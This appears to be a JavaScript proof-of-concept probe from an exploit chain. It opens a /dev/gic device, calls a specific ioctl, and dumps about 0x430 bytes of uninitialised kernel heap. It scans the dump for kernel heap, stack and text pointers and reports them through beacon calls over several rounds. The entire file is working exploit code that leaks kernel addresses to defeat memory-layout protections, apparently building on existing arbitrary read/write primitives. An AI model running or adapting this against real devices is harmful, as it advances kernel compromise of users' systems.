// probe441 — /dev/gic uninitialised-tail kernel heap disclosure.
//
// The op-map audit shows the ioctl's op is never read by the kernel: every call
// is the hard-coded SBL channel 6 / type 2 service (GicGetData). The handler
// copies 0x470 bytes back to the user buffer, but the firmware writes only the
// first ~0x40 bytes of the out region. The out region lives in a 0x4000
// malloc(0x102) that is NOT zeroed, so resp[0x40..0x46f] is uninitialised kernel
// heap. This probe dumps it, scans for DMAP/stack/text pointers, and repeats to
// see whether the tail is stable or freshly-freed data.
//
// Rounds: 0 open | 1 op0 dump | 2 op0 repeat | 3 summary
const SYS = { open: 5, ioctl: 54 };
let path = 0, req = 0, arg = 0, fd = -1;
let tail1 = '', ptrs = 0, rc1 = -2, rc2 = -2, tail2 = '';
function cls(v) {
  if (v === 0n) return '0';
  if (v < 0x10000000000n) return 'user';
  if (v >= 0xffff800000000000n && v < 0xffffd00000000000n) return 'heap';
  if (v >= 0xffffff0000000000n && v < 0xffffff9000000000n) return 'stack';
  if (v >= 0xffffffff80000000n) return 'text';
  return 'other';
}
function scan() {
  const hits = [];
  for (let off = 0x40; off + 8 <= 0x470; off += 8) {
    const v = BigInt.asUintN(64, read64(req + off));
    const c = cls(v);
    if (c === 'heap' || c === 'stack' || c === 'text') {
      hits.push(`+${off.toString(16)}=0x${v.toString(16)}(${c})`);
      if (hits.length >= 10) break;
    }
  }
  return hits.join('|') || 'none';
}
function poc_prepare() {
  const s = '/dev/gic'; path = malloc(16);
  for (let i = 0; i < s.length; i++) write8(path + i, s.charCodeAt(i)); write8(path + s.length, 0);
  req = malloc(0x470); arg = malloc(16);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function buildOp(op) {
  for (let i = 0; i < 0x470; i++) write8(req + i, 0x41);
  write64(arg + 0, BigInt(req));
  write32(arg + 8, op);
  write32(arg + 0xc, 0xffffffff);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.open, address: t.syscall_wrapper, args: [path, 2], tag: 'open' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  buildOp(0);
  return [
    { rax: SYS.ioctl, address: t.syscall_wrapper, args: [fd, 0xc0104701, arg], tag: 'gic' + R },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  const rc = read_uint32(read_memory(arg + 0xc, 4, 's'), 0);
  let hex = '';
  try { hex = hex_bytes(read_memory(req + 0x40, 0x40, 'GIC43')); } catch (x) { hex = 'err'; }
  if (R === 1) {
    rc1 = rc; tail1 = hex; ptrs = scan();
    beacon('P441L', `rc=0x${(rc >>> 0).toString(16)}|tail=0x${hex}|ptrs=${ptrs}`);
    return false;
  }
  if (R === 2) {
    rc2 = rc; tail2 = hex;
    beacon('P441R', `rc=0x${(rc >>> 0).toString(16)}|tail=0x${hex}|sameTail=${tail1 === tail2 ? 1 : 0}|ptrs=${scan()}`);
    return false;
  }
  beacon('P441', `fd=${fd}|rc=${rc1},${rc2}|ptrs=${ptrs}`);
  return false;
}
function poc_finish() {}
